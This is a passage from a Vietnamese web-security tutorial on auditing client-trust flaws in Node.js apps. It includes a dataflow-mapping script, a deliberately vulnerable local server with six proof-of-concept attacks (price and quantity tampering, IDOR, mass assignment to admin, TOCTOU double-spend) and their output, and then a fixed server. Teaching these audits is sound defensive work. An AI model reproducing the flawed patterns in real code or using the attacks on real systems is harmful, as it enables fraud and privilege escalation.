const SOURCE_RE = /&#92;b(req&#92;.body|req&#92;.query|req&#92;.params|req&#92;.headers|req&#92;.cookies)&#92;b/g;
const CLIENT_TRUST_RE = /&#92;b(unitPrice|price|total|discount|role|isAdmin|userId|contentType|key)&#92;b/g;
const SINK_RE = /&#92;b(db&#92;.exec|db&#92;.query|&#92;$queryRaw|createPresignedUrl|queueCleanupJob|users&#92;.update|execFile|exec|fs&#92;.unlink)&#92;b/g;
const ROUTE_RE = /router&#92;.(get|post|put|patch|delete)&#92;(&#92;s*['"]([^'"]+)['"]([^)]*)&#92;)/g;

const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'sec-10-3-map-'));
try {
  createSampleRepo(tmpDir);
  const files = walkJsFiles(tmpDir);

  console.log('=== STEP 1: ENTRYPOINT &amp; AUTH MAP ===');
  for (const f of files) {
    const src = fs.readFileSync(f.full, 'utf8');
    for (const m of src.matchAll(ROUTE_RE)) {
      const method = m[1].toUpperCase();
      const routePath = m[2];
      const args = m[3];
      const hasAuth = /requireAuth|authenticate/.test(args);
      const isPublicExpected = routePath === '/api/health';
      const flag = hasAuth ? 'AUTH' : (isPublicExpected ? 'PUBLIC-OK' : 'REVIEW: NO-AUTH');
      console.log(&#96;[&#36;{flag}] &#36;{method.padEnd(6)} &#36;{routePath.padEnd(26)} (&#36;{f.rel})&#96;);
    }
  }

  console.log('&#92;n=== STEP 2: HUMAN REVIEW QUEUE (SOURCE -&gt; TRUST -&gt; SINK) ===');
  for (const f of files) {
    const lines = fs.readFileSync(f.full, 'utf8').split('&#92;n');
    const sources = new Set();
    const trustFields = new Set();
    const sinks = [];
    lines.forEach((line, idx) =&gt; {
      const codeOnly = line.replace(/&#92;/&#92;/.*$/, '');
      for (const m of codeOnly.matchAll(SOURCE_RE)) sources.add(m[1]);
      if (/req&#92;.(body|query|params)/.test(codeOnly)) {
        for (const m of codeOnly.matchAll(CLIENT_TRUST_RE)) trustFields.add(m[1]);
      }
      for (const m of codeOnly.matchAll(SINK_RE)) sinks.push(&#96;&#36;{m[1]}@L&#36;{idx + 1}&#96;);
    });
    if (sources.size === 0 &amp;&amp; sinks.length === 0) continue;
    console.log(&#96;File: &#36;{f.rel}&#96;);
    console.log(&#96;  Sources     : &#36;{[...sources].join(', ') || '(none)'}&#96;);
    console.log(&#96;  Trust alerts: &#36;{[...trustFields].join(', ') || '(inspect spread/destructure)'}&#96;);
    console.log(&#96;  Sinks       : &#36;{sinks.join(', ') || '(none)'}&#96;);
  }
} finally {
  fs.rmSync(tmpDir, { recursive: true, force: true });
}</code></pre>

<p>Chạy <code>node chay/sec-10-3-ra-soat/01-dataflow-map.mjs</code>:</p>
<div class="out">=== STEP 1: ENTRYPOINT &amp; AUTH MAP ===
[PUBLIC-OK] GET    /api/health                (src/routes/health.js)
[AUTH] POST   /api/orders                (src/routes/orders.js)
[REVIEW: NO-AUTH] GET    /api/admin/orders/export   (src/routes/orders.js)
[AUTH] PATCH  /api/profile               (src/routes/profile.js)
[AUTH] POST   /api/uploads/presign       (src/routes/uploads.js)
[AUTH] POST   /api/uploads/complete      (src/routes/uploads.js)

=== STEP 2: HUMAN REVIEW QUEUE (SOURCE -&gt; TRUST -&gt; SINK) ===
File: src/routes/orders.js
  Sources     : req.body, req.query
  Trust alerts: userId, unitPrice
  Sinks       : db.exec@L10
File: src/routes/profile.js
  Sources     : req.body
  Trust alerts: (inspect spread/destructure)
  Sinks       : users.update@L8
File: src/routes/uploads.js
  Sources     : req.body
  Trust alerts: contentType, key
  Sinks       : createPresignedUrl@L8, queueCleanupJob@L14</div>

<p>Nhìn kết quả trên: chỉ trong một giây, bạn bỏ qua ngay <code>health.js</code>, bắt tại trận một tuyến xuất dữ liệu quản trị quên gắn middleware đăng nhập (<code>[REVIEW: NO-AUTH] GET /api/admin/orders/export</code>), và có ngay hàng đợi đọc bằng mắt trỏ đúng 3 tệp và 4 dòng nóng: <code>orders.js</code> (đọc <code>userId</code> và <code>unitPrice</code> ngay trước <code>db.exec@L10</code>), <code>profile.js</code> (<code>req.body</code> chảy thẳng vào <code>users.update@L8</code> — cần soi chỗ trải object <code>...req.body</code>!), và <code>uploads.js</code> (<code>contentType</code> cùng <code>key</code> chảy vào <code>createPresignedUrl@L8</code> và <code>queueCleanupJob@L14</code>).</p>

<h3>5. Thực hành Bước 2: Rà soát và chứng minh 6 lỗi tin client &amp; tranh chấp cục bộ (app cố ý có lỗ)</h3>
<p>Khi đọc mã thấy một luồng dữ liệu đáng nghi, đừng đoán mò — hãy <strong>chứng minh nó bằng một bản tái hiện tối thiểu cục bộ (PoC — Proof of Concept)</strong>. Demo 2 bật một backend HTTP + SQLite nội bộ ở <code>127.0.0.1:18561</code> chứa 6 lỗ hổng rất hay gặp từ bản đồ và bảng trên — bao gồm cả tuyến <code>PATCH /api/profile</code> gán hàng loạt vừa bị gắn cờ ở Demo 1 và đòn gửi hai request song song để phá số dư ví (TOCTOU) (lưu ý: mô-đun có sẵn <code>node:sqlite</code> chạy không cần cờ từ Node &ge; 22.13 / 23.4 và có thể in <code>ExperimentalWarning</code> là bình thường; trên Node 22.5–22.12 cần thêm cờ <code>--experimental-sqlite</code>). Hãy để ý: mọi request đều dùng Bearer token đăng nhập hợp lệ (<code>tok-an</code> hoặc <code>tok-binh</code>) và toàn bộ câu SQL đều đã tham số hoá (<code>?</code>), nhưng cả 6 đòn phá logic và tranh chấp vẫn thành công trọn vẹn:</p>

<pre><code class="language-javascript"><span class="tok-comment">// chay/sec-10-3-ra-soat/02-audit-client-trust-vuln.mjs</span>
<span class="tok-comment">// Demo cục bộ (127.0.0.1:18561) minh hoạ 6 lỗi tin client &amp; tranh chấp TOCTOU thật</span>
<span class="tok-comment">// mà máy quét tự động thường bỏ sót, chỉ rà soát luồng dữ liệu mới bắt được.</span>
import http from 'node:http';
import { DatabaseSync } from 'node:sqlite';

const PORT = 18561;
const TOKENS = {
  'tok-an': { userId: 'u-an', role: 'student' },
  'tok-binh': { userId: 'u-binh', role: 'student' },
};

const db = new DatabaseSync(':memory:');
db.exec(&#96;
  CREATE TABLE users (id TEXT PRIMARY KEY, display_name TEXT NOT NULL, role TEXT NOT NULL);
  CREATE TABLE wallets (user_id TEXT PRIMARY KEY, balance INTEGER NOT NULL);
  CREATE TABLE products (id TEXT PRIMARY KEY, title TEXT NOT NULL, unit_price INTEGER NOT NULL);
  CREATE TABLE orders (
    id INTEGER PRIMARY KEY AUTOINCREMENT,
    owner_id TEXT NOT NULL,
    product_id TEXT NOT NULL,
    quantity INTEGER NOT NULL,
    total INTEGER NOT NULL,
    status TEXT NOT NULL
  );
  CREATE TABLE objects (key TEXT PRIMARY KEY, owner_id TEXT NOT NULL, content_type TEXT NOT NULL);

  INSERT INTO users VALUES ('u-an', 'An Nguyen', 'student'), ('u-binh', 'Binh Tran', 'student');
  INSERT INTO wallets VALUES ('u-an', 500000), ('u-binh', 500000);
  INSERT INTO products VALUES ('book-sec', 'Web Security Handbook', 200000);
  INSERT INTO orders (owner_id, product_id, quantity, total, status)
    VALUES ('u-an', 'book-sec', 1, 200000, 'PENDING');
  INSERT INTO objects VALUES ('users/u-binh/private-demo.mp4', 'u-binh', 'video/mp4');
&#96;);

function readJson(req) {
  return new Promise((resolve) =&gt; {
    let raw = '';
    req.on('data', (c) =&gt; (raw += c));
    req.on('end', () =&gt; {
      try { resolve(raw ? JSON.parse(raw) : {}); } catch { resolve({}); }
    });
  });
}

function sendJson(res, status, data) {
  res.writeHead(status, { 'Content-Type': 'application/json' });
  res.end(JSON.stringify(data));
}

function getSession(req) {
  const auth = req.headers.authorization || '';
  const token = auth.startsWith('Bearer ') ? auth.slice(7) : '';
  return TOKENS[token] || null;
}

const server = http.createServer(async (req, res) =&gt; {
  const url = new URL(req.url, &#96;http://127.0.0.1:&#36;{PORT}&#96;);
  const session = getSession(req);
  if (!session) return sendJson(res, 401, { error: 'UNAUTHENTICATED' });

  <span class="tok-comment">// LỖI 1, 2 &amp; 6: Tin unitPrice, quantity (có thể âm!), userId, và kiểm rồi mới trừ tách rời (TOCTOU)</span>
  if (req.method === 'POST' &amp;&amp; url.pathname === '/api/orders') {
    const body = await readJson(req);
    const payerId = body.userId || session.userId; <span class="tok-comment">// LỖI 2: tin userId do client gửi</span>
    const total = body.unitPrice * body.quantity;  <span class="tok-comment">// LỖI 1: tin giá và dấu số lượng từ client</span>
    const wallet = db.prepare('SELECT balance FROM wallets WHERE user_id = ?').get(payerId);
    if (total &gt; 0 &amp;&amp; wallet.balance &lt; total) {
      return sendJson(res, 400, { error: 'INSUFFICIENT_BALANCE' });
    }
    <span class="tok-comment">// LỖI 6 (TOCTOU): Khoảng trễ bất đồng bộ (vd: gọi cổng thanh toán/CSDL) giữa lúc kiểm và lúc trừ</span>
    await new Promise((r) =&gt; setTimeout(r, 40));
    db.prepare('UPDATE wallets SET balance = balance - ? WHERE user_id = ?').run(total, payerId);
    const info = db.prepare(
      'INSERT INTO orders (owner_id, product_id, quantity, total, status) VALUES (?, ?, ?, ?, ?)'
    ).run(payerId, body.productId, body.quantity, total, 'PAID');
    return sendJson(res, 201, { orderId: Number(info.lastInsertRowid), payerId, total });
  }

  <span class="tok-comment">// LỖI 3A: Presign ký thẳng ContentType client khai, không lọc kiểu nguy hiểm</span>
  if (req.method === 'POST' &amp;&amp; url.pathname === '/api/uploads/presign') {
    const body = await readJson(req);
    return sendJson(res, 200, {
      signedContentType: body.contentType, <span class="tok-comment">// LỖI: chấp nhận cả image/svg+xml hoặc text/html!</span>
      key: &#96;users/&#36;{session.userId}/&#36;{body.filename}&#96;,
    });
  }

  <span class="tok-comment">// LỖI 3B: Complete &amp; tác vụ dọn dẹp tin key client gửi mà không kiểm chủ sở hữu</span>
  if (req.method === 'POST' &amp;&amp; url.pathname === '/api/uploads/complete') {
    const body = await readJson(req);
    if (!/^users&#92;/.+&#92;.mp4$/.test(body.key || '')) {
      return sendJson(res, 400, { error: 'INVALID_KEY_FORMAT' });
    }
    <span class="tok-comment">// Mô phỏng bước dọn dẹp khi kiểm tra lỗi: xoá luôn key bất kỳ client đưa lên!</span>
    const deleted = db.prepare('DELETE FROM objects WHERE key = ?').run(body.key);
    return sendJson(res, 200, { acceptedKey: body.key, cleanupDeletedRows: deleted.changes });
  }

  <span class="tok-comment">// LỖI 4: Tuyến tải tài liệu tin cờ clientStatus thay vì đọc trạng thái thật trong CSDL</span>
  if (req.method === 'POST' &amp;&amp; url.pathname === '/api/orders/1/download') {
    const body = await readJson(req);
    if (body.clientStatus === 'PAID') {
      return sendJson(res, 200, { downloadUrl: '/downloads/web-security-handbook.pdf', note: 'UNLOCKED_BY_CLIENT_FLAG' });
    }
    return sendJson(res, 403, { error: 'PAYMENT_REQUIRED' });
  }

  <span class="tok-comment">// LỖI 5: Gán hàng loạt (Mass assignment) — trộn thẳng req.body vào lệnh cập nhật hồ sơ</span>
  if (req.method === 'PATCH' &amp;&amp; url.pathname === '/api/profile') {
    const body = await readJson(req);
    const current = db.prepare('SELECT display_name, role FROM users WHERE id = ?').get(session.userId);
    const merged = { ...current, ...body }; <span class="tok-comment">// mô phỏng ORM update({ data: { ...req.body } })</span>
    const nextName = merged.displayName ?? merged.display_name;
    db.prepare('UPDATE users SET display_name = ?, role = ? WHERE id = ?')
      .run(nextName, merged.role, session.userId);
    return sendJson(res, 200, { id: session.userId, displayName: nextName, role: merged.role });
  }

  sendJson(res, 404, { error: 'NOT_FOUND' });
});

async function call(pathName, body, token = 'tok-an', method = 'POST') {
  const r = await fetch(&#96;http://127.0.0.1:&#36;{PORT}&#36;{pathName}&#96;, {
    method,
    headers: { 'Content-Type': 'application/json', Authorization: &#96;Bearer &#36;{token}&#96; },
    body: JSON.stringify(body),
  });
  return { status: r.status, data: await r.json() };
}

await new Promise((r) =&gt; server.listen(PORT, '127.0.0.1', r));
try {
  console.log('=== VULNERABLE SERVER AUDIT (127.0.0.1:18561) ===');
  console.log('Initial wallets:', JSON.stringify(db.prepare('SELECT user_id, balance FROM wallets ORDER BY user_id').all()));

  <span class="tok-comment">// PoC 1: Số lượng âm + tự đặt giá giúp cộng ngược tiền vào ví của kẻ xấu</span>
  const p1 = await call('/api/orders', { productId: 'book-sec', unitPrice: 100000, quantity: -3 });
  console.log('[FINDING 1 - Price/Qty tamper]   status=' + p1.status, JSON.stringify(p1.data));

  <span class="tok-comment">// PoC 2: Gửi userId của nạn nhân để trừ tiền ví Bình bằng token của An</span>
  const p2 = await call('/api/orders', { userId: 'u-binh', productId: 'book-sec', unitPrice: 200000, quantity: 1 });
  console.log('[FINDING 2 - Client userId IDOR] status=' + p2.status, JSON.stringify(p2.data));

  <span class="tok-comment">// PoC 3A &amp; 3B: Ký nguyên kiểu SVG nguy hiểm + xoá khoá tệp của nạn nhân</span>
  const p3a = await call('/api/uploads/presign', { filename: 'badge.svg', contentType: 'image/svg+xml' });
  const p3b = await call('/api/uploads/complete', { key: 'users/u-binh/private-demo.mp4' });
  console.log('[FINDING 3A - Presign SVG/HTML]  status=' + p3a.status, JSON.stringify(p3a.data));
  console.log('[FINDING 3B - Unowned key del]   status=' + p3b.status, JSON.stringify(p3b.data));

  <span class="tok-comment">// PoC 4: Đơn #1 vẫn đang PENDING trong CSDL, nhưng client gửi clientStatus=PAID</span>
  const p4 = await call('/api/orders/1/download', { clientStatus: 'PAID' });
  console.log('[FINDING 4 - Workflow bypass]    status=' + p4.status, JSON.stringify(p4.data));

  <span class="tok-comment">// PoC 5: Gán hàng loạt trên PATCH /api/profile tự nâng vai trò từ student lên admin</span>
  const p5 = await call('/api/profile', { displayName: 'An', role: 'admin' }, 'tok-an', 'PATCH');
  console.log('[FINDING 5 - Mass assignment]    status=' + p5.status, JSON.stringify(p5.data));

  <span class="tok-comment">// PoC 6: Tranh chấp TOCTOU — Bình còn 300000, bắn 2 đơn 200000 song song -&gt; ví âm!</span>
  const [p6a, p6b] = await Promise.all([
    call('/api/orders', { productId: 'book-sec', unitPrice: 200000, quantity: 1 }, 'tok-binh'),
    call('/api/orders', { productId: 'book-sec', unitPrice: 200000, quantity: 1 }, 'tok-binh'),
  ]);
  const raceStatuses = [p6a.status, p6b.status].sort((a, b) =&gt; a - b);
  const binhAfter = db.prepare('SELECT balance FROM wallets WHERE user_id = ?').get('u-binh');
  console.log('[FINDING 6 - TOCTOU double-spend] statuses=' + JSON.stringify(raceStatuses) + ' binhBalance=' + binhAfter.balance);

  console.log('Final wallets:', JSON.stringify(db.prepare('SELECT user_id, balance FROM wallets ORDER BY user_id').all()));
  console.log('Final users:', JSON.stringify(db.prepare('SELECT id, role FROM users ORDER BY id').all()));
  console.log('Remaining objects:', JSON.stringify(db.prepare('SELECT key, owner_id FROM objects').all()));
} finally {
  server.close();
  db.close();
}</code></pre>

<p>Chạy <code>node chay/sec-10-3-ra-soat/02-audit-client-trust-vuln.mjs</code>:</p>
<div class="out">=== VULNERABLE SERVER AUDIT (127.0.0.1:18561) ===
Initial wallets: [{"user_id":"u-an","balance":500000},{"user_id":"u-binh","balance":500000}]
[FINDING 1 - Price/Qty tamper]   status=201 {"orderId":2,"payerId":"u-an","total":-300000}
[FINDING 2 - Client userId IDOR] status=201 {"orderId":3,"payerId":"u-binh","total":200000}
[FINDING 3A - Presign SVG/HTML]  status=200 {"signedContentType":"image/svg+xml","key":"users/u-an/badge.svg"}
[FINDING 3B - Unowned key del]   status=200 {"acceptedKey":"users/u-binh/private-demo.mp4","cleanupDeletedRows":1}
[FINDING 4 - Workflow bypass]    status=200 {"downloadUrl":"/downloads/web-security-handbook.pdf","note":"UNLOCKED_BY_CLIENT_FLAG"}
[FINDING 5 - Mass assignment]    status=200 {"id":"u-an","displayName":"An","role":"admin"}
[FINDING 6 - TOCTOU double-spend] statuses=[201,201] binhBalance=-100000
Final wallets: [{"user_id":"u-an","balance":800000},{"user_id":"u-binh","balance":-100000}]
Final users: [{"id":"u-an","role":"admin"},{"id":"u-binh","role":"student"}]
Remaining objects: []</div>

<p>Hãy dừng lại đọc kỹ ba dòng cuối. Chỉ bằng những request JSON hoàn toàn bình thường của người dùng đã đăng nhập — không một ký tự SQL injection hay XSS nào — An đã biến <code>500.000</code> thành <code>800.000</code> nhờ đặt mua <code>-3</code> cuốn sách, rút <code>200.000</code> từ ví Bình bằng cách gửi <code>userId: "u-binh"</code>, xin được URL ký sẵn kiểu <code>image/svg+xml</code>, xoá sạch video riêng tư của Bình (<code>Remaining objects: []</code>), tải chùa cuốn sách chưa thanh toán với <code>clientStatus: "PAID"</code>, tự nâng quyền từ <code>student</code> lên <code>admin</code> qua lỗi gán hàng loạt ở <code>PATCH /api/profile</code>, và khi bắn hai đơn <code>200.000</code> song song vào số dư <code>300.000</code> còn lại của Bình thì cả hai đều qua lọt (<code>[201,201]</code>), kéo ví âm xuống <code>-100.000</code>.</p>

<h3>6. Thực hành Bước 3: Vá tận gốc ("server là nguồn chân lý duy nhất") và khoá bằng test hồi quy</h3>
<p>Quy tắc vàng để vá mọi lỗi tin client cực kỳ gọn: <strong>chỉ coi gói tin client là lời đề nghị ý định, tuyệt đối không coi là nguồn chân lý.</strong> Client chỉ được nói <em>"tôi muốn mua 1 cuốn <code>book-sec</code>"</em>; còn server mới là nơi quyết định <em>ai</em> đang gọi (<code>session.userId</code>), <em>giá bao nhiêu</em> (tra từ bảng <code>products</code>), <em>số dư có đủ không</em> (trong câu lệnh nguyên tử <code>UPDATE ... WHERE balance &gt;= ?</code>), <em>kiểu MIME an toàn nào</em> được ký, <em>ai sở hữu</em> khoá tệp, và <em>đơn hàng #1 đã thực sự <code>PAID</code> trong CSDL hay chưa</em>.</p>

<p>Để ý hai kỹ thuật phòng thủ gọn gàng trong Demo 3 dưới đây: (1) destructuring danh sách trắng <code>const { productId, quantity } = body</code> bỏ qua hoàn toàn mọi <code>userId</code> hay <code>unitPrice</code> kẻ xấu nhét thêm vào JSON; (2) kiểm tra <code>debit.changes !== 1</code> sau câu <code>UPDATE wallets SET balance = balance - ? WHERE user_id = ? AND balance &gt;= ?</code> vừa chặn âm ví vừa chặn luôn lỗi tranh chấp (race condition) khi gửi nhiều request song song.</p>

<pre><code class="language-javascript"><span class="tok-comment">// chay/sec-10-3-ra-soat/03-audit-client-trust-fixed.mjs</span>
<span class="tok-comment">// Demo cục bộ (127.0.0.1:18562) vá tận gốc cả 6 lỗi tin client &amp; tranh chấp TOCTOU</span>
<span class="tok-comment">// bằng cách đưa server + CSDL làm nguồn chân lý duy nhất.</span>
import http from 'node:http';
import { DatabaseSync } from 'node:sqlite';

const PORT = 18562;
const TOKENS = {
  'tok-an': { userId: 'u-an', role: 'student' },
  'tok-binh': { userId: 'u-binh', role: 'student' },
};

const ACTIVE_TYPES = new Set([
  'text/html',
  'application/xhtml+xml',
  'image/svg+xml',
  'text/javascript',
  'application/javascript',
  'application/xml',
  'text/xml',
]);
const ACTIVE_EXT_RE = /&#92;.(html?|svg|js|mjs|xhtml|xml)$/i;

function safePresignContentType(declaredType, filename) {
  const norm = String(declaredType || '').split(';')[0].trim().toLowerCase();
  if (!norm || ACTIVE_TYPES.has(norm) || ACTIVE_EXT_RE.test(String(filename || ''))) {
    return 'application/octet-stream';
  }
  return norm;
}

function keyBelongsToUser(key, userId) {
  const s = String(key || '');
  if (s.includes('..') || s.includes('&#92;&#92;')) return false;
  return s.startsWith(&#96;users/&#36;{userId}/&#96;);
}

const db = new DatabaseSync(':memory:');
db.exec(&#96;
  CREATE TABLE users (id TEXT PRIMARY KEY, display_name TEXT NOT NULL, role TEXT NOT NULL);
  CREATE TABLE wallets (user_id TEXT PRIMARY KEY, balance INTEGER NOT NULL);
  CREATE TABLE products (id TEXT PRIMARY KEY, title TEXT NOT NULL, unit_price INTEGER NOT NULL);
  CREATE TABLE orders (
    id INTEGER PRIMARY KEY AUTOINCREMENT,
    owner_id TEXT NOT NULL,
    product_id TEXT NOT NULL,
    quantity INTEGER NOT NULL,
    total INTEGER NOT NULL,
    status TEXT NOT NULL
  );
  CREATE TABLE objects (key TEXT PRIMARY KEY, owner_id TEXT NOT NULL, content_type TEXT NOT NULL);

  INSERT INTO users VALUES ('u-an', 'An Nguyen', 'student'), ('u-binh', 'Binh Tran', 'student');
  INSERT INTO wallets VALUES ('u-an', 500000), ('u-binh', 500000);
  INSERT INTO products VALUES ('book-sec', 'Web Security Handbook', 200000);
  INSERT INTO orders (owner_id, product_id, quantity, total, status)
    VALUES ('u-an', 'book-sec', 1, 200000, 'PENDING');
  INSERT INTO objects VALUES ('users/u-binh/private-demo.mp4', 'u-binh', 'video/mp4');
&#96;);

function readJson(req) {
  return new Promise((resolve) =&gt; {
    let raw = '';
    req.on('data', (c) =&gt; (raw += c));
    req.on('end', () =&gt; {
      try { resolve(raw ? JSON.parse(raw) : {}); } catch { resolve({}); }
    });
  });
}

function sendJson(res, status, data) {
  res.writeHead(status, { 'Content-Type': 'application/json' });
  res.end(JSON.stringify(data));
}

function getSession(req) {
  const auth = req.headers.authorization || '';
  const token = auth.startsWith('Bearer ') ? auth.slice(7) : '';
  return TOKENS[token] || null;
}

const server = http.createServer(async (req, res) =&gt; {
  const url = new URL(req.url, &#96;http://127.0.0.1:&#36;{PORT}&#96;);
  const session = getSession(req);
  if (!session) return sendJson(res, 401, { error: 'UNAUTHENTICATED' });

  <span class="tok-comment">// VÁ 1, 2 &amp; 6: Lấy người gọi từ phiên; tra giá từ CSDL; kiểm số lượng; trừ tiền nguyên tử</span>
  if (req.method === 'POST' &amp;&amp; url.pathname === '/api/orders') {
    const body = await readJson(req);
    const { productId, quantity } = body; <span class="tok-comment">// Danh sách trắng; bỏ qua userId &amp; unitPrice!</span>
    if (typeof productId !== 'string' || !Number.isInteger(quantity) || quantity &lt; 1 || quantity &gt; 20) {
      return sendJson(res, 400, { error: 'INVALID_ORDER_INPUT' });
    }
    const product = db.prepare('SELECT id, unit_price FROM products WHERE id = ?').get(productId);
    if (!product) return sendJson(res, 404, { error: 'PRODUCT_NOT_FOUND' });

    <span class="tok-comment">// Kể cả có bước I/O bất đồng bộ trước khi trừ, điều kiện SQL nguyên tử vẫn chặn trừ hai lần</span>
    await new Promise((r) =&gt; setTimeout(r, 40));

    const total = product.unit_price * quantity;
    const actorId = session.userId;

    db.exec('BEGIN');
    try {
      const debit = db.prepare(
        'UPDATE wallets SET balance = balance - ? WHERE user_id = ? AND balance &gt;= ?'
      ).run(total, actorId, total);
      if (debit.changes !== 1) {
        db.exec('ROLLBACK');
        return sendJson(res, 400, { error: 'INSUFFICIENT_BALANCE' });
      }
      const info = db.prepare(
        'INSERT INTO orders (owner_id, product_id, quantity, total, status) VALUES (?, ?, ?, ?, ?)'
      ).run(actorId, product.id, quantity, total, 'PAID');
      db.exec('COMMIT');
      return sendJson(res, 201, { orderId: Number(info.lastInsertRowid), payerId: actorId, total });
    } catch (err) {
      db.exec('ROLLBACK');
      return sendJson(res, 500, { error: 'ORDER_FAILED' });
    }
  }

  <span class="tok-comment">// VÁ 3A: Hạ các kiểu nội dung chủ động (HTML/SVG/JS/XML) về application/octet-stream</span>
  if (req.method === 'POST' &amp;&amp; url.pathname === '/api/uploads/presign') {
    const body = await readJson(req);
    const safeName = String(body.filename || 'file.bin').replace(/[^a-zA-Z0-9._-]/g, '_');
    const signedContentType = safePresignContentType(body.contentType, safeName);
    return sendJson(res, 200, {
      signedContentType,
      key: &#96;users/&#36;{session.userId}/&#36;{safeName}&#96;,
    });
  }

  <span class="tok-comment">// VÁ 3B: Kiểm chủ sở hữu ở cả hàm xử lý LẪN câu lệnh DELETE trong CSDL</span>
  if (req.method === 'POST' &amp;&amp; url.pathname === '/api/uploads/complete') {
    const body = await readJson(req);
    if (!keyBelongsToUser(body.key, session.userId)) {
      return sendJson(res, 403, { error: 'KEY_NOT_OWNED' });
    }
    const deleted = db.prepare('DELETE FROM objects WHERE key = ? AND owner_id = ?').run(body.key, session.userId);
    return sendJson(res, 200, { acceptedKey: body.key, cleanupDeletedRows: deleted.changes });
  }

  <span class="tok-comment">// VÁ 4: Đọc trạng thái thật + chủ sở hữu trong CSDL; bỏ qua clientStatus hoàn toàn</span>
  if (req.method === 'POST' &amp;&amp; url.pathname === '/api/orders/1/download') {
    const order = db.prepare('SELECT id, owner_id, status FROM orders WHERE id = ? AND owner_id = ?')
      .get(1, session.userId);
    if (!order) return sendJson(res, 404, { error: 'ORDER_NOT_FOUND' });
    if (order.status !== 'PAID') return sendJson(res, 403, { error: 'PAYMENT_REQUIRED' });
    return sendJson(res, 200, { downloadUrl: '/downloads/web-security-handbook.pdf' });
  }

  <span class="tok-comment">// VÁ 5: Danh sách trắng chỉ cho sửa displayName; bỏ qua role và mọi trường thừa</span>
  if (req.method === 'PATCH' &amp;&amp; url.pathname === '/api/profile') {
    const body = await readJson(req);
    const { displayName } = body; <span class="tok-comment">// Danh sách trắng tường minh; không bao giờ chạm tới role</span>
    if (typeof displayName !== 'string' || displayName.trim().length &lt; 1 || displayName.length &gt; 60) {
      return sendJson(res, 400, { error: 'INVALID_DISPLAY_NAME' });
    }
    db.prepare('UPDATE users SET display_name = ? WHERE id = ?').run(displayName.trim(), session.userId);
    const updated = db.prepare('SELECT id, display_name, role FROM users WHERE id = ?').get(session.userId);
    return sendJson(res, 200, { id: updated.id, displayName: updated.display_name, role: updated.role });
  }

  sendJson(res, 404, { error: 'NOT_FOUND' });
});

async function call(pathName, body, token = 'tok-an', method = 'POST') {
  const r = await fetch(&#96;http://127.0.0.1:&#36;{PORT}&#36;{pathName}&#96;, {
    method,
    headers: { 'Content-Type': 'application/json', Authorization: &#96;Bearer &#36;{token}&#96; },
    body: JSON.stringify(body),
  });
  return { status: r.status, data: await r.json() };
}

await new Promise((r) =&gt; server.listen(PORT, '127.0.0.1', r));
try {
  console.log('=== HARDENED SERVER RE-VERIFICATION (127.0.0.1:18562) ===');
  console.log('Initial wallets:', JSON.stringify(db.prepare('SELECT user_id, balance FROM wallets ORDER BY user_id').all()));

  <span class="tok-comment">// Kiểm lại 1: Số lượng âm bị từ chối</span>
  const r1 = await call('/api/orders', { productId: 'book-sec', unitPrice: 100000, quantity: -3 });
  console.log('[CHECK 1 - Negative qty blocked] status=' + r1.status, JSON.stringify(r1.data));

  <span class="tok-comment">// Kiểm lại 2: Bỏ qua userId &amp; unitPrice client; trừ đúng chủ phiên theo giá CSDL 200000</span>
  const r2 = await call('/api/orders', { userId: 'u-binh', productId: 'book-sec', unitPrice: 1, quantity: 1 });
  console.log('[CHECK 2 - Server price &amp; actor] status=' + r2.status, JSON.stringify(r2.data));

  <span class="tok-comment">// Kiểm lại 3A &amp; 3B: SVG bị hạ về octet-stream; key của người khác bị chặn 403</span>
  const r3a = await call('/api/uploads/presign', { filename: 'badge.svg', contentType: 'image/svg+xml' });
  const r3b = await call('/api/uploads/complete', { key: 'users/u-binh/private-demo.mp4' });
  console.log('[CHECK 3A - SVG downgraded]      status=' + r3a.status, JSON.stringify(r3a.data));
  console.log('[CHECK 3B - Unowned key 403]     status=' + r3b.status, JSON.stringify(r3b.data));

  <span class="tok-comment">// Kiểm lại 4: Bỏ qua cờ từ client; đơn #1 đang PENDING vẫn bị từ chối</span>
  const r4 = await call('/api/orders/1/download', { clientStatus: 'PAID' });
  console.log('[CHECK 4 - DB status enforced]   status=' + r4.status, JSON.stringify(r4.data));

  <span class="tok-comment">// Kiểm lại 5: Trường thừa role=admin bị bỏ qua trên PATCH /api/profile; vai trò giữ nguyên student</span>
  const r5 = await call('/api/profile', { displayName: 'An', role: 'admin' }, 'tok-an', 'PATCH');
  console.log('[CHECK 5 - Mass assign blocked]  status=' + r5.status, JSON.stringify(r5.data));

  <span class="tok-comment">// Kiểm lại 6: An còn 300000; 2 đơn 200000 bắn song song -&gt; chỉ 1 đơn qua, số dư còn 100000</span>
  const [r6a, r6b] = await Promise.all([
    call('/api/orders', { productId: 'book-sec', quantity: 1 }, 'tok-an'),
    call('/api/orders', { productId: 'book-sec', quantity: 1 }, 'tok-an'),
  ]);
  const raceStatuses = [r6a.status, r6b.status].sort((a, b) =&gt; a - b);
  const anAfter = db.prepare('SELECT balance FROM wallets WHERE user_id = ?').get('u-an');
  console.log('[CHECK 6 - Parallel race safe]   statuses=' + JSON.stringify(raceStatuses) + ' anBalance=' + anAfter.balance);

  console.log('Final wallets:', JSON.stringify(db.prepare('SELECT user_id, balance FROM wallets ORDER BY user_id').all()));
  console.log('Final users:', JSON.stringify(db.prepare('SELECT id, role FROM users ORDER BY id').all()));
  console.log('Remaining objects:', JSON.stringify(db.prepare('SELECT key, owner_id FROM objects').all()));
} finally {
  server.close();
  db.close();
}</code></pre>

<p>Chạy <code>node chay/sec-10-3-ra-soat/03-audit-client-trust-fixed.mjs</code>:</p>
<div class="out">=== HARDENED SERVER RE-VERIFICATION (127.0.0.1:18562) ===
Initial wallets: [{"user_id":"u-an","balance":500000},{"user_id":"u-binh","balance":500000}]
[CHECK 1 - Negative qty blocked] status=400 {"error":"INVALID_ORDER_INPUT"}
[CHECK 2 - Server price &amp; actor] status=201 {"orderId":2,"payerId":"u-an","total":200000}
[CHECK 3A - SVG downgraded]      status=200 {"signedContentType":"application/octet-stream","key":"users/u-an/badge.svg"}
[CHECK 3B - Unowned key 403]     status=403 {"error":"KEY_NOT_OWNED"}
[CHECK 4 - DB status enforced]   status=403 {"error":"PAYMENT_REQUIRED"}
[CHECK 5 - Mass assign blocked]  status=200 {"id":"u-an","displayName":"An","role":"student"}
[CHECK 6 - Parallel race safe]   statuses=[201,400] anBalance=100000
Final wallets: [{"user_id":"u-an","balance":100000},{"user_id":"u-binh","balance":500000}]
Final users: [{"id":"u-an","role":"student"},{"id":"u-binh","role":"student"}]
